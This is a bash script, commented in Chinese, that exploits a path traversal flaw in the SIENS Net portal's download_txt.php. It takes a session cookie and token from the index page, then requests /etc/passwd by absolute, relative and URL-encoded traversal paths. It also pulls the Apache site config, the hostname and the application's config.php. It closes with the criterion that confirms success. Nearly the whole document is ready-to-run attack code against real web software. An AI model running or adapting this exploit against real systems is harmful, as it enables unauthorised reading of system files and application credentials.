#!/usr/bin/env bash
# SIENS Net portal /includes/download_txt.php 任意文件读取（path traversal）
# 用法: ./siens_download_txt_traversal.sh https://<HOST>
set -u
HOST="${1:?usage: $0 https://<HOST>}"
OUT="dl_$$"; mkdir -p "$OUT"

# --- 1) 成对取半匿名会话（Cookie 与 sessao 必须同一次 GET） ---
curl -sk --noproxy '*' -c "$OUT/ck.txt" "$HOST/index.php" -o "$OUT/index.html"
SID=$(grep -oP 'var\s+sessao\s*=\s*"\K[0-9a-f]+' "$OUT/index.html" | head -1)
if [ -z "${SID:-}" ]; then echo "[-] 首页未取到 var sessao（不是 SIENS 线或页面结构变了）"; exit 1; fi
echo "[+] sessao=$SID  (cookie=$(grep -c "$SID" "$OUT/ck.txt"))"

dl() { # dl <服务端路径> <本地名>
  curl -sk --noproxy '*' -b "$OUT/ck.txt" -D "$OUT/$2.hdr" \
    "$HOST/includes/download_txt.php?sessao=$SID&arquivo=$1" -o "$OUT/$2"
  echo "[$2] $(head -1 "$OUT/$2.hdr" | tr -d '\r') size=$(wc -c < "$OUT/$2")"
  grep -i '^content-disposition' "$OUT/$2.hdr" | tr -d '\r'
}

# --- 2) 绝对路径判定 ---
dl "/etc/passwd" passwd.abs
head -1 "$OUT/passwd.abs"
# --- 3) 相对穿越复验 ---
dl "../../../../../../etc/passwd" passwd.rel
dl "%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd" passwd.enc
# --- 4) 定位根与隐藏目录 ---
dl "/etc/apache2/sites-enabled/000-default.conf" apache.conf
dl "/etc/hostname" hostname
dl "/siens/v8/siensnet/includes/config.php" config.php

echo "[*] 输出目录: $OUT"
echo "[*] 判据: 200 + Content-Disposition attachment + 正文有 root:x:0:0 即成立"